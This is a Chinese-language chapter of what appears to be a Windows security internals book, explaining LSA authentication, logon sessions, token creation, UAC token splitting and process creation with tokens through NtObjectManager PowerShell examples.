PS> Get-LsaPackage | Select-Object Name, Comment
Name                                         Comment
----                                         -------
Negotiate                                    Microsoft Package Negotiator ❶
NegoExtender                                 NegoExtender Security Package
Kerberos                                     Microsoft Kerberos V1.0
NTLM                                         NTLM Security Package ❷
TSSSP                                        TS Service Security Package
pku2u                                        PKU2U Security Package
CloudAP                                      Cloud AP Security Package
WDigest                                      Digest Authentication for Windows
Schannel                                     Schannel Security Package
Microsoft Unified Security Protocol Provider Schannel Security Package
Default TLS SSP                              Schannel Security Package
CREDSSP                                      Microsoft CredSSP Security Provider
~~~

*代码清单 12-1：枚举受支持的安全包*

应用通常通过统一接口使用安全包。LsaLogonUser 接收身份验证包标识符及与该包匹配的认证数据；SSPI 则提供网络安全上下文建立与后续安全服务的接口。两组接口职责不同，并不要求应用直接实现 Kerberos 或 NTLM 的网络消息。

本例列出了 Negotiate❶ 和与 NTLM 相关的安全包❷。MSV1_0（Microsoft Authentication Package V1.0）是 Windows 的身份验证包名称，与本地账户验证及 NTLM 相关的处理有关；NTLM 则指相应的网络身份验证协议。应区分软件组件名称、API 接口和实际在线路上使用的协议。

Negotiate 安全包能够根据身份验证场景选择合适的协议。例如，用户向本地 SAM 数据库进行身份验证时，Negotiate 可能选择 NTLM；用户向域进行身份验证时，则可能选择 Kerberos。

不同身份验证包支持的认证数据类型及登录方式并不相同。NTLM 的质询—响应证明依赖适用的密码派生凭据；Kerberos 的初始认证除密码方式外，还可以使用 PKINIT 等公钥机制。在网络认证中，应用也可使用既有安全上下文或系统管理的凭据，而不必每次重新收集用户密码。

#### 本地身份验证

下面详细分析 `LsaLogonUser` 如何验证用户身份。图 12-2 展示了针对本地 SAM 数据库中用户的身份验证过程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure12-2.webp)

图 12-2：使用 LsaLogonUser 的本地身份验证过程

由于 `LsaLogonUser` API 的参数较多，应用程序通常会使用系统提供的封装 API。例如，`LogonUser` 接收用户名、域名、密码和登录类型，再将这些信息转换为底层安全包所需的参数格式。

随后，LogonUser 的底层登录流程将适用的认证数据交给 LSA❶，由相应身份验证包处理。本例使用由 MSV1_0.DLL 实现的 MSV1_0 身份验证包。这是本地账户登录流程，不需要因此假设一定发生了 NTLM 网络协议交换。

安全包首先检查用户是否存在于本地 SAM 数据库中。如果存在，就将用户密码转换为 NT 哈希（详见第 10 章），并与数据库中保存的值进行比较❷。如果哈希匹配且用户账户已启用，身份验证便可以继续。安全包还会从 SAM 中读取用户的账户信息，例如组成员身份，以供后续步骤使用。

取得用户的组成员身份和账户信息后，安全包还需要检查本地安全策略是否允许该用户执行所请求的登录类型❸。主要检查内容是用户是否拥有对应的账户权限。表 12-2 列出了各登录类型所需的允许权限和拒绝权限。

请注意，`NewCredentials` 登录类型不要求特定的账户权限，原因将在后面的“网络凭据”部分解释。

表 12-2. 登录类型所需的账户权限

| 登录类型 | 允许的账户权限 | 拒绝的账户权限 |
| --- | --- | --- |
| Interactive | `SeInteractiveLogonRight` | `SeDenyInteractiveLogonRight` |
| Batch | `SeBatchLogonRight` | `SeDenyBatchLogonRight` |
| Service | `SeServiceLogonRight` | `SeDenyServiceLogonRight` |
| Network | `SeNetworkLogonRight` | `SeDenyNetworkLogonRight` |
| NetworkCleartext | `SeNetworkLogonRight` | `SeDenyNetworkLogonRight` |
| NewCredentials | 不适用 | 不适用 |
| RemoteInteractive | `SeRemoteInteractiveLogonRight` | `SeDenyRemoteInteractiveLogonRight` |
| Unlock | 与 Interactive 或 RemoteInteractive 相同 | 与 Interactive 或 RemoteInteractive 相同 |

如果用户没有获得所需的账户权限，或者被明确拒绝相应权限，身份验证就会失败。身份验证还可能受到其他本地策略限制。例如，管理员可以限制用户允许登录的时间段，甚至限制用户只能在一周中的特定日期登录。只要用户不满足其中任何一项策略要求，安全包就会拒绝此次身份验证。

如果用户凭据有效，并且所有策略检查均通过，LSA 就可以使用 `NtCreateToken` 系统调用，根据从 SAM 和 LSA 策略数据库中取得的用户信息及特权创建令牌❹。应用程序随后会收到令牌句柄，并可以在相应权限允许的范围内使用该令牌进行模拟或创建进程，具体内容已在第 4 章介绍。

#### 域身份验证

向域控制器进行身份验证的总体过程与本地身份验证相似，但其中仍有一些值得注意的差异。图 12-3 展示了域身份验证过程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure12-3.webp)

图 12-3：使用 LsaLogonUser 的域身份验证过程

域身份验证同样从应用程序向 LSA 进程中的 `LsaLogonUser` API 提交凭据和其他参数开始❶。此时，API 通常会使用 Negotiate 安全包，以选择合适的身份验证安全包。

为了便于说明，本例仍然使用 NTLM。但在现代 Windows 网络中，更常见的是 Kerberos。Kerberos 交互式身份验证的过程更加复杂，因此第 14 章会专门介绍其细节。

Windows 还支持在线身份验证协议，例如用于 Microsoft 账户和 Azure Active Directory 账户的协议。这类账户使用 *CloudAP* 安全包进行身份验证。如果 Negotiate 判断 CloudAP 是最合适的安全包，就会自动选择它。该选择过程的详细机制超出了本书的讨论范围；第 15 章会介绍 Negotiate 的部分工作方式。

本例使用 MSV1_0 处理域交互式登录。成员计算机不能将本机 SAM 作为域账户的权威身份来源，因此需要定位相应域控制器，并通过 Netlogon 安全通道提交适用的交互式登录验证信息。MS-NRPC 定义了不同登录信息结构及相应保护规则。这里讨论的是域交互式登录，不应与第 13 章中向成员服务器传递 NTLM 网络质询—响应数据的场景混为一谈。

虽然 Windows 已不再将 Netlogon 协议作为主域身份验证的首选机制，但该协议并未从系统中移除。遗留协议在技术过时或安全要求变化后仍继续存在，可能带来严重的安全问题。例如，CVE-2020-1472（又称 *Zerologon*）就是 Netlogon 协议中的严重漏洞。由于协议使用的加密机制存在缺陷，未经身份验证的用户也可能借此危害整个域环境。

域控制器会在域用户数据库中验证用户凭据❷。对于现代 Windows 版本，该数据库就是 Active Directory，而不是 SAM。用户账户还必须处于启用状态，身份验证才能成功。如果凭据匹配，域控制器就会从 Active Directory 中读取用户信息，并将其返回给客户端系统。

用户凭据验证成功后，客户端系统还会检查本地策略❸，以确定是否允许该用户使用所请求的登录类型，以及是否满足时间等其他限制。如果所有检查都通过，LSA 就会创建令牌并将其返回给应用程序❹。

#### 缓存域凭据

当加入域的 Windows 计算机与企业网络断开连接，或者域控制器暂时不可用时，用户如何登录计算机？如果每次身份验证都必须通过网络联系域控制器，那么用户可能连登录系统并修改网络配置的机会都没有。虽然可以为每个用户额外创建一个本地账户，但这并不是理想的解决方案。

为支持离线登录，Windows 可以根据本机安全策略保存此前成功域登录的验证信息。域控制器不可达且满足缓存登录条件时，系统可以在本机检查用户提交的认证信息，并依据缓存记录及适用策略允许交互式登录。缓存是否启用、保存哪些用户的信息以及具体凭据类型取决于配置和实现；并非每次任意形式的域网络身份验证都会更新这一缓存。

缓存域登录并不是一次在线 KDC 认证，也不会仅凭缓存验证成功而签发新的 TGT。如果网络尚未恢复且没有适用的网络凭据，用户可能无法访问要求在线域认证的资源。网络恢复后，系统可根据当前登录方式和凭据可用性进行相应网络身份验证。

上一章提到，这些缓存凭据保存在 SECURITY 注册表配置单元中。本书不再深入讨论其内部存储方式，因为该实现可能会随着 Windows 版本变化。

#### 登录会话与控制台会话

`LsaLogonUser` 请求本地安全机构执行登录操作。身份验证成功后，相关身份验证包和 LSA 建立登录会话（Logon Session），并构造与该会话相关的安全上下文及访问令牌。本节讨论这一过程所涉及的会话信息，而不是某一种认证协议的所有实现细节。

第 4 章介绍过访问令牌的 Authentication ID。这个局部唯一标识符（Locally Unique Identifier，LUID）用于关联令牌所代表的登录会话。一个登录会话可以对应多个令牌实例；令牌自身的 Token ID 则用于区分具体令牌对象。

首先，使用 PowerShell 的 `Get-NtLogonSession` 命令查询 LSA 中当前存在的登录会话，如代码清单 12-2 所示。若要查看系统上的全部登录会话，应以管理员身份运行该命令。

~~~
PS> Get-NtLogonSession | Sort-Object LogonId
LogonId           UserName                     LogonType          SessionId
-------           --------                     ---------          ---------
❶ 00000000-000003E4 NT AUTHORITY\NETWORK SERVICE Service            0
00000000-000003E5 NT AUTHORITY\LOCAL SERVICE   Service            0
❷ 00000000-000003E7 NT AUTHORITY\SYSTEM          UndefinedLogonType 0
❸ 00000000-00006A39 Font Driver Host\UMFD-0      Interactive        0
00000000-00006A96 Font Driver Host\UMFD-1      Interactive        1
00000000-0000C5E9 Window Manager\DWM-1         Interactive        1
❹ 00000000-00042A51 GRAPHITE\user                Interactive        1
00000000-00042AB7 GRAPHITE\user                Interactive        1
00000000-000E7A72 Font Driver Host\UMFD-3      Interactive        2
00000000-000E7CF2 Window Manager\DWM-3         Interactive        2
~~~

*代码清单 12-2：显示当前所有登录会话*

输出中的前两个会话属于服务账户❶，这一点可以从 `LogonType` 列看出。第三个会话同样属于 *SYSTEM*，但它的登录类型为 `UndefinedLogonType`❷。这是因为内核在 LSA 进程启动之前就已经创建了 SYSTEM 登录会话，因此该会话并不是通过常规身份验证过程建立的。

其余会话对应交互式账户❸。其中只有一个账户是实际通过身份验证登录的用户❹；其他账户属于系统进程，例如用户模式字体驱动程序（User-Mode Font Driver Host，UMFD）和桌面窗口管理器（Desktop Window Manager，DWM）。这里不再深入讨论这些系统进程。

本例中同一个管理员用户对应两个登录会话，是 UAC 管理员令牌拆分的结果。启用 UAC 的交互式登录会为该管理员建立两个相关但独立的登录会话：一个对应日常使用的筛选令牌，另一个对应提升操作所需的完整管理员令牌。两个会话分别具有不同的 Logon ID（LUID），并通过令牌的 Linked Token 关系关联。它们不是同一个令牌的两个句柄，也不是共享同一 Authentication ID 的普通令牌副本。第 4 章介绍过令牌拆分；本章后面的令牌创建部分会进一步说明这两个登录会话如何形成。

输出同时包含 `LogonId` 与 `SessionId`，但它们描述的是不同维度：`LogonId` 是登录会话的 LUID，对应访问令牌中的 `AuthenticationId`；`SessionId` 是 Windows 会话编号，用于区分交互式会话、服务会话及远程桌面会话等运行环境。一个 Windows Session 可以包含多个 Logon Session；同一个用户也可以在不同 Windows Session 中拥有不同的登录会话。访问令牌还具有独立的 `TokenId`，用于区分令牌对象本身。

| 标识 | 含义 | 典型关系 |
| --- | --- | --- |
| `TokenId` | 标识一个具体令牌对象 | 复制或创建令牌时会得到不同的 Token ID |
| `AuthenticationId` / `LogonId` | 标识令牌所属的登录会话 | 同一登录会话派生出的普通令牌副本通常共享该值 |
| `SessionId` | 标识 Windows 交互/终端服务会话 | 同一桌面会话中的不同登录会话可以具有相同值 |

UAC 的管理员令牌拆分是一个需要单独识别的情况：筛选令牌与关联的提升令牌各自对应独立登录会话，因此它们的 `AuthenticationId` 不同，但仍通过 Linked Token 信息相互关联。参见 [Microsoft：TOKEN_CONTROL](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-token_control) 和 [LSA Logon Sessions](https://learn.microsoft.com/en-us/windows/win32/secauthn/lsa-logon-sessions)。

![Logon ID、Token ID 与 Session ID](./image/diagrams/logon-id-session-id.svg)

*补充示意图：UAC 管理员交互式登录会建立筛选令牌与提升令牌对应的两个相关登录会话。两者具有不同的 Authentication ID，但共享同一个 Windows Session ID，并通过 Linked Token 关系关联。*

LSA 登录会话信息包含与其关联的 Windows 会话编号，而不意味着所有引用该登录会话的令牌都必须处在同一个交互环境中。代码清单 12-3 使用 `Get-NtConsoleSession` 查看 Windows 会话信息。

~~~
PS> Get-NtConsoleSession
SessionId UserName      SessionName            State
--------- --------      -----------            -----
0                       Services               Disconnected
1         GRAPHITE\user 31C5CE94259D4006A9E4#0 Active
2                       Console                Connected
~~~

*代码清单 12-3：显示当前控制台会话*

`SessionName` 列表示控制台会话所连接的位置。会话 0 是服务控制台，仅用于系统服务。对于该会话，`State` 显示为 `Disconnected`，因为它没有显示用户界面。

会话 1 是用户成功完成交互式身份验证后按需创建的。这里的 `UserName` 列显示已经通过身份验证的用户。由于当前 PowerShell 就是在该会话中运行，因此其状态为 `Active`。会话名称是一个唯一值，在本例中表明这是一个远程桌面连接。

最后，会话 2 对应物理控制台。它的状态为 `Connected`，因为系统当前在该会话中运行 LogonUI，以便用户能够从计算机本地登录。不过，此时该会话中还没有通过身份验证的用户，因此 `UserName` 列为空。

图 12-4 总结了示例中登录会话和控制台会话之间的关系。背景中的灰色框表示控制台会话，前景中的白色框表示登录会话。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure12-4.webp)

图 12-4：控制台会话与登录会话

可以看到，控制台会话 0 包含服务登录会话，例如 Local System、Network Service 和 Local Service。Local System 登录会话也用于在控制台会话 2 中运行的 LogonUI 进程。右下方的控制台会话 1 则包含同一用户的两个登录会话：一个对应 UAC 管理员令牌，另一个对应经过筛选的非管理员令牌。

#### 网络凭据

安全包可以管理与登录会话相关联的网络认证凭据，使应用访问其他服务时不必重复要求用户输入信息。可用凭据的种类与保留条件取决于登录类型、认证包、登录方式及系统保护策略。普通 Network 登录通常不会为服务端提供可任意用于后续网络认证的用户凭据；NetworkCleartext 则是具有不同凭据处理语义的登录类型。其名称描述本地登录接口如何处理凭据，不应直接理解为某个网络协议必然以明文传输密码。

新凭据（NewCredentials）登录类型的行为有所不同：它不会用新提供的用户名和密码重新验证一个本地用户。系统会以调用者当前的安全上下文为基础创建新的登录上下文，并将另一组凭据保存为该上下文的出站网络凭据。令牌在本机仍代表调用者原来的用户身份和本地权限；访问远程资源时，系统才尝试使用新提供的凭据进行网络身份验证。

因此，NewCredentials 不是“切换成本地另一个用户”，也不是立即完成一次远程登录。调用 `LsaLogonUser` 或 `LogonUser` 时不会验证新提供的网络凭据；只有当后续连接实际使用它们时，目标服务或远程计算机才会验证这些凭据。即使密码错误，本地令牌仍可能成功创建，但访问远程资源时会因凭据无效而失败。Win32 `LogonUser` 将此模式称为 `LOGON32_LOGON_NEW_CREDENTIALS`，并要求使用 `LOGON32_PROVIDER_WINNT50`。参见 [Microsoft：LogonUser](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-logonuserw)。

后续章节会进一步介绍网络身份验证，以及它如何使用登录会话中保存的网络凭据。

##### 补充原理：凭据、登录会话与令牌的生命周期

用户账户是一种身份记录，可以由 SID 唯一标识。登录会话是某次认证或相应登录操作建立的本机安全上下文记录，使用 Logon ID（LUID）区分。访问令牌则是内核管理的安全对象，用来表达某个进程或线程进行访问时所代表的身份及授权属性。

这三者不能互相替代。同一用户可能通过桌面、远程桌面、计划任务等方式形成不同登录会话；同一登录会话也可能关联多个令牌实例。令牌的 Authentication ID 关联登录会话，而 Token ID 区分令牌对象。Windows Session ID 则描述会话环境，不是账户 SID 或登录会话的唯一身份标识。

**容易混淆的三类缓存或记录**

| 数据 | 管理目的 | 与登录状态的关系 |
| --- | --- | --- |
| 缓存域登录信息 | 支持域控制器不可达时的适用本地交互式登录 | 可在后续登录中使用，不表示当前存在在线域会话 |
| 安全包管理的登录会话凭据 | 支持该安全上下文的后续身份验证 | 受登录类型、凭据形式及保护策略影响 |
| Kerberos 票据缓存 | 保存特定登录上下文中的票据及相应凭据 | 受票据有效期、续订、登录会话及安全包管理规则约束 |

同一台计算机可能同时存在上述不同数据。缓存域登录成功不等于已经取得 TGT；存在 TGT 也不等于当前所有应用会话都已经完成远程认证。

LSA 登录会话具有引用生命周期。身份验证包在适用登录过程中建立会话，LSA 依据返回的验证信息创建令牌；引用该会话的令牌及其副本可以延长会话的存在时间。因此，桌面退出、单个进程关闭、令牌对象删除以及所有关联安全状态释放并不是必然同时发生的事件。微软的 LSA Logon Sessions 文档描述了以引用计数管理常规登录会话的机制。

资源访问时，系统关注的是请求对应的有效访问令牌及资源安全描述符，而不是重新让用户输入密码，也不是通过查询缓存中是否存在 TGT 来直接决定是否允许文件访问。阅读第 4 章的访问令牌、第 12 章的登录会话和第 14 章的 Kerberos 时，应将这三部分知识连贯起来。

参考：[LSA Logon Sessions](https://learn.microsoft.com/en-us/windows/win32/secauthn/lsa-logon-sessions)、[LSA Authentication Functions](https://learn.microsoft.com/en-us/windows/win32/secauthn/authentication-functions)、[Cached domain logon information](https://learn.microsoft.com/en-us/troubleshoot/windows-server/user-profiles-and-logon/cached-domain-logon-information)、[Credentials Processes in Windows Authentication](https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/credentials-processes-in-windows-authentication)、[MS-NRPC：NETLOGON_INTERACTIVE_INFO](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nrpc/af76351f-ef69-46bc-a451-e4c4b99bac4a)。

#### 令牌创建

登录会话建立后，LSA 根据认证结果和本机安全策略收集创建访问令牌所需的信息，例如用户 SID、组 SID、特权、Authentication ID 以及其他安全属性。这些数据随后通过相应内核接口构造令牌对象。本书以 `NtCreateToken` 说明底层令牌创建机制；具体系统路径还取决于登录类型、认证包及安全配置。

令牌中的组身份并非只来自一种目录查询。以域用户的 Winlogon 交互登录为例，域认证可以提供账户及组相关授权信息，本机还会依据本地组关系、登录类型和本地安全策略构造最终的组及特权集合。本地账户登录则主要使用本机账户及安全策略信息。表 12-3 展示了示例用户 *alice* 的组分配结果。

| 组名 | 组来源 |
| --- | --- |
| `MINERAL\alice` | 域用户账户 |
| `MINERAL\Domain Users` | 域组成员资格 |
| `Authentication authority asserted identity` | 身份验证过程中自动生成 |
| `NT AUTHORITY\Claims Valid` | 身份验证过程中自动生成 |
| `MINERAL\Local Resource` | 域本地资源组成员资格 |
| `BUILTIN\Administrators` | 本地组成员资格 |
| `BUILTIN\Users` | 本地组成员资格 |
| `NT AUTHORITY\INTERACTIVE` | 自动 LSA 组 |
| `NT AUTHORITY\Authenticated Users` | 自动 LSA 组 |
| `Everyone` | 自动 LSA 组 |
| `Mandatory Label\High Mandatory Level` | 完整性级别 |
| `NT AUTHORITY\LogonSessionId_0_6077548` | Winlogon 添加的组 |
| `LOCAL` | Winlogon 添加的组 |

表中汇集了多类安全信息：用户身份、组身份、身份验证与登录相关 SID，以及完整性级别等。并非每一行都表示普通组成员身份；例如用户 SID 是主体身份，完整性标签参与强制访问控制。下面分别解释这些信息的来源。

第一项来自域用户账户本身。如果执行的是本地身份验证，该项则来自本地用户账户。

接下来是域组成员资格。这些组来自前一章讨论过的通用组和全局组范围。在本例中，*alice* 属于 *Domain Users* 组。另外两个组会在身份验证过程中自动生成。其中，*Authentication authority asserted identity* 组与 *Service for User（S4U）* 功能有关，第 14 章介绍 Kerberos 身份验证时会进一步讨论。

第三类来源是适用的域本地资源组。域身份验证返回的授权信息可以包含相关组身份与属性。在本章所述 Netlogon 场景中，这些数据通过适用的登录验证信息结构返回；Kerberos 场景则使用 PAC 等授权数据结构。不能将 Netlogon 返回的数据结构直接等同于 Kerberos PAC。第 14 章将进一步讨论 PAC 的作用。

接下来，LSA 会将用户所属的本地组加入令牌。这些本地组可以根据身份验证过程中提供的域 SID 来确定。

系统还会根据登录身份、登录类型及其他条件加入相应的众所周知 SID（Well-known SID）。例如普通成功认证的用户上下文通常包含 Everyone 和 Authenticated Users；交互式登录还可能包含 INTERACTIVE。特殊身份、匿名上下文及受限制令牌的行为不能一概而论。表 12-4 列出了与不同登录类型相关的 SID。

完整性级别（Integrity Level）是令牌的独立安全属性。典型 UAC 环境中，管理员的提升令牌通常具有 High 完整性级别，而经过筛选的普通运行令牌通常为 Medium。SYSTEM 上下文常使用 System 完整性级别；实际级别由令牌创建方式与适用策略决定，不能仅凭 Administrators 组成员身份推断当前进程的完整性级别。

表 12-4. 不同登录类型加入令牌的 SID

| 登录类型 | 名称 | SID |
| --- | --- | --- |
| 交互式 | `NT AUTHORITY\INTERACTIVE` | `S-1-5-4` |
| 批处理 | `NT AUTHORITY\BATCH` | `S-1-5-3` |
| 服务 | `NT AUTHORITY\SERVICE` | `S-1-5-6` |
| 网络 | `NT AUTHORITY\NETWORK` | `S-1-5-2` |
| 网络明文 | `NT AUTHORITY\NETWORK` | `S-1-5-2` |
| 新凭据 | 与原始令牌相同 | 不适用 |
| 远程交互式 | `NT AUTHORITY\INTERACTIVE`；`NT AUTHORITY\REMOTE INTERACTIVE LOGON` | `S-1-5-4`；`S-1-5-14` |
| 解锁 | 与被解锁的登录会话相同 | 不适用 |

为不同登录类型分配不同 SID，可以让安全描述符根据登录类型限制资源访问。例如，安全描述符可以显式拒绝 `NT AUTHORITY\NETWORK` SID 的访问，从而阻止通过网络身份验证的用户访问该资源，而不影响其他已通过身份验证的用户。

最后一类 SID 是 Winlogon 在调用 `LsaLogonUser` 时添加的组。该 API 允许拥有 `SeTcbPrivilege` 的调用者向新建令牌中添加任意组 SID，因此 Winlogon 会加入一个登录会话 SID 和一个 *LOCAL* SID。

登录会话 SID 中的两个 RID 值，是从 `NtAllocateLocallyUniqueId` 系统调用生成的 LUID 中提取的两个 32 位整数。你可能会认为，这个 LUID 应当与登录会话本身使用的 LUID 相同，但事实并非如此。由于该 SID 在调用 LSA 创建登录会话之前就已经生成，因此它无法使用后续创建登录会话时分配的 LUID。该 SID 用于保护临时资源，例如用户的 `BaseNamedObjects` 目录。

> **注意**
>
> 如果创建令牌时没有指定登录会话 SID，LSA 会自动添加一个。它仍然遵循相同的生成方式，因此该 SID 使用的 LUID 与令牌所属登录会话的 LUID 不同。

如第 10 章所述，普通登录令牌的系统特权与目标计算机上的用户权利分配有关，系统根据适用的用户与组身份等信息构造令牌，并可能应用进一步限制。即使用户通过域认证，不同域成员机的本地特权配置仍可能不同。域组策略可以集中管理这些本地设置，但改变策略分配并不会直接重写所有现有令牌。

如果用户被视为管理员、系统启用了 UAC，并且用户使用交互式或远程交互式登录类型进行身份验证，LSA 会先创建完整令牌和相应登录会话，然后再创建该令牌的一个经过筛选的副本。该副本拥有独立的登录会话，并通过 `NtFilterToken` 移除管理员特权（详见第 4 章）。随后，LSA 将两个令牌关联起来，并把经过筛选的令牌返回给调用者。这也解释了为什么代码清单 12-2 中同一个用户会对应两个登录会话。

可以通过调整系统的 UAC 设置禁用令牌拆分。对于内置的 *Administrator* 账户，默认也不会执行令牌拆分。该账户在安装 Windows 时创建，其 SID 的最后一个 RID 固定为 500。LSA 会检查用户 SID 的最后一个 RID；如果值为 500，就会识别出这是内置 Administrator 账户，并跳过令牌拆分。

### 从 PowerShell 中使用 LsaLogonUser API

了解 `LsaLogonUser` 的工作方式后，下面来看如何通过 NtObjectManager PowerShell 模块调用它。

除非当前 PowerShell 进程拥有 `SeTcbPrivilege`，否则 API 的某些功能会受到限制，例如向新令牌中添加任意组 SID。不过，只要知道用户的用户名和密码，仍然可以创建该用户的令牌。

可以使用 `Get-NtToken` 命令，并指定 `Logon` 参数来调用该 API。代码清单 12-4 展示了如何使用 `Get-NtToken` 对用户进行身份验证。

~~~
PS> $password = Read-Host -AsSecureString -Prompt "Password"
Password: ********
PS> $token = Get-NtToken -Logon -User user -Domain $env:COMPUTERNAME
-Password $password -LogonType Network
PS> Get-NtLogonSession -Token $token
LogonId           UserName         LogonType SessionId
-------           --------         --------- ---------
00000000-9BBFFF01 GRAPHITE\user    Network   3
~~~

*代码清单 12-4：认证用户*

不要直接在命令行中输入密码。这里使用 `Read-Host` 的 `AsSecureString` 参数，将密码读取为安全字符串。

然后调用 `Get-NtToken`，指定用户名、域名和密码。本例将域设置为本地计算机名，表示要使用本地账户进行身份验证。可以指定不同的登录类型；这里选择 `Network`，因为该登录类型适用于所有用户。其他登录类型能否使用，则取决于用户被分配的账户权限。

> **注意**
>
> 默认情况下，`LsaLogonUser` 不允许在物理控制台以外的场景中使用空密码账户进行身份验证。如果尝试使用空密码账户执行该命令，调用会失败。

登录类型还决定 `LsaLogonUser` 返回的令牌类型。系统会根据令牌的预期用途（例如创建进程或模拟）选择主令牌或模拟令牌。表 12-5 列出了登录类型与令牌类型之间的对应关系。需要注意，主令牌和模拟令牌可以通过复制进行转换，因此令牌并非只能用于表中所列的用途。

表 12-5. 登录类型与令牌类型

| 登录类型 | 令牌类型 |
| --- | --- |
| Interactive | 主令牌 |
| Batch | 主令牌 |
| Service | 主令牌 |
| Network | 模拟令牌 |
| NetworkCleartext | 模拟令牌 |
| NewCredentials | 主令牌 |
| RemoteInteractive | 主令牌 |
| Unlock | 主令牌 |

代码清单 12-4 中的命令返回了一个模拟令牌。你可能会疑惑：如果令牌属于另一个用户，而调用者没有启用 `SeImpersonatePrivilege`，为什么仍然允许模拟它？

这是因为本例通过 `LsaLogonUser` 使用显式凭据创建令牌，LSA 将令牌的起源登录会话（`TOKEN_ORIGIN.OriginatingLogonSession`）记录为发起这次登录请求的调用者会话。该值与调用者主令牌的 `AuthenticationId` 相同，因此满足 SRM 模拟检查中的一项特殊允许条件：调用者或其同一登录会话中的进程，曾使用显式凭据创建该令牌。此时即使调用者没有 `SeImpersonatePrivilege`，仍可能允许模拟该令牌。

这不是对任意令牌的通用豁免。令牌仍必须具有 `SecurityImpersonation` 或更高的模拟级别，并继续通过完整性级别、提升状态和沙盒限制等检查；由网络身份验证产生的令牌，其 `OriginatingLogonSession` 还可能为零。代码清单 12-5 使用 `Get-NtTokenId` 检查本例中的起源 ID 与调用者身份验证 ID 是否匹配。参见 [Microsoft：TOKEN_ORIGIN](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-token_origin) 和 [ImpersonateLoggedOnUser](https://learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/nf-securitybaseapi-impersonateloggedonuser)。

~~~
PS> Get-NtTokenId -Authentication
LUID
----
00000000-000A0908

PS> Get-NtTokenId -Token $token -Origin
LUID
----
00000000-000A0908
~~~

*代码清单 12-5：比较身份验证 ID 与起源 ID*

首先查询当前主令牌的身份验证 ID，然后查询新令牌的起源 ID。输出表明两者相同。

不过，模拟该令牌仍有一个限制：如果被验证的用户属于 Administrators 组，而身份验证使用的登录类型不是 `Interactive`，此路径不会像交互式登录那样返回一对 UAC 链接令牌；它可能返回一个未经过筛选、具有高完整性级别的管理员令牌。高完整性级别本身就会阻止中等完整性级别的进程模拟该令牌。

由于返回的令牌句柄具有写访问权限，可以在受控实验中将令牌的完整性级别降低为中等，再测试模拟结果。代码清单 12-6 展示了这一过程。这里要与第 4 章的模拟检查顺序一起阅读：完整性级别检查与 UAC 提升标志检查是两个独立条件。如果目标令牌还带有提升标志，而调用者主令牌没有相应提升状态，那么仅降低完整性级别仍不足以通过后续检查。本例的 `Test-NtTokenImpersonation` 结果只说明该次令牌没有被提升标志检查拒绝，不能推广为“降低完整性级别即可模拟任意管理员令牌”。

~~~
PS> Get-NtTokenIntegrityLevel -Token $token
High

PS> Test-NtTokenImpersonation $token
False

PS> Set-NtTokenIntegrityLevel -Token $token Medium
PS> Test-NtTokenImpersonation $token
True
~~~

*代码清单 12-6：测试返回令牌的模拟能力*

本例中，经过身份验证的用户属于 *Administrators* 组，因此令牌具有高完整性级别。第一次尝试模拟时，命令返回 `False`。将令牌完整性级别设置为中等后，再次检查便返回 `True`。


### 使用令牌创建新进程

如果你使用返回主令牌的登录类型，可能会认为该令牌足以让你创建新进程。为了测试这一点，请以非管理员用户身份运行代码清单 12-7，并确保将用户名更改为有效账户。




```
PS> $token = Get-NtToken -Logon -User user -Domain $env:COMPUTERNAME
-Password $password -LogonType Interactive
PS> New-Win32Process cmd.exe -Token $token
Exception calling "CreateProcess": "A required privilege is not held
by the client"
```


*代码清单 12-7：使用已认证令牌创建新进程*

你会发现创建新进程会失败。原因不只是令牌是否为主令牌，还包括调用进程是否具备相应权限、令牌句柄是否具有所需访问权，以及目标令牌是否可以分配给新进程。

`CreateProcessAsUser` 使用指定的主令牌创建进程。调用者通常需要 `SeIncreaseQuotaPrivilege`；如果传入的令牌不可直接分配，还可能需要 `SeAssignPrimaryTokenPrivilege`。因此，不能把该 API 的失败简单归结为“缺少 SeAssignPrimaryTokenPrivilege”，也不能认为拥有此特权就自动满足所有创建条件。若传入的是调用者自身主令牌的受限版本，`SeAssignPrimaryTokenPrivilege` 可能并非必需。

`New-Win32Process` 首先尝试使用 `CreateProcessAsUser`。如果该路径因权限或令牌条件失败，模块还可以回退到 `CreateProcessWithTokenW`。这个 API 的权限边界不同：调用进程必须启用 `SeImpersonatePrivilege`，并且传入的令牌句柄必须具有 `TOKEN_QUERY`、`TOKEN_DUPLICATE` 和 `TOKEN_ASSIGN_PRIMARY` 等访问权。这里说的是 `CreateProcessWithTokenW` 对**调用者**的 API 要求；它与第 4 章 `SeTokenCanImpersonate` 在给目标线程分配模拟令牌时，依据目标线程所属进程主令牌进行检查，是两个不同的检查点。它并不是由辅助登录服务代替调用者绕过权限检查；调用者自身仍须满足 API 的要求。

还要注意，`CreateProcessWithTokenW` 创建的进程默认运行在调用者所在的 Windows Session 中，而不是自动切换到令牌的 `SessionId`。如果需要在令牌指定的另一个终端服务会话中创建进程，应使用满足相应权限要求的 `CreateProcessAsUser` 路径。

另一个选择是 `CreateProcessWithLogonW`。它接收用户名、域名和密码，并在 API 内部完成登录及进程创建，因此调用者不需要预先调用 `LogonUser` 获取令牌，也不要求调用者持有 `SeAssignPrimaryTokenPrivilege` 或 `SeImpersonatePrivilege`。不过，目标账户必须具有本机“允许本地登录”权限。`New-Win32Process` 的 `Credential` 参数使用这一凭据式路径；如果指定 `LOGON_NETCREDENTIALS_ONLY`，则对应前面介绍的 NewCredentials 模式，本地身份沿用调用者，替代凭据只用于后续出站网络连接。参见 [Microsoft：CreateProcessAsUserW](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessasuserw)、[CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw) 和 [CreateProcessWithLogonW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithlogonw)。

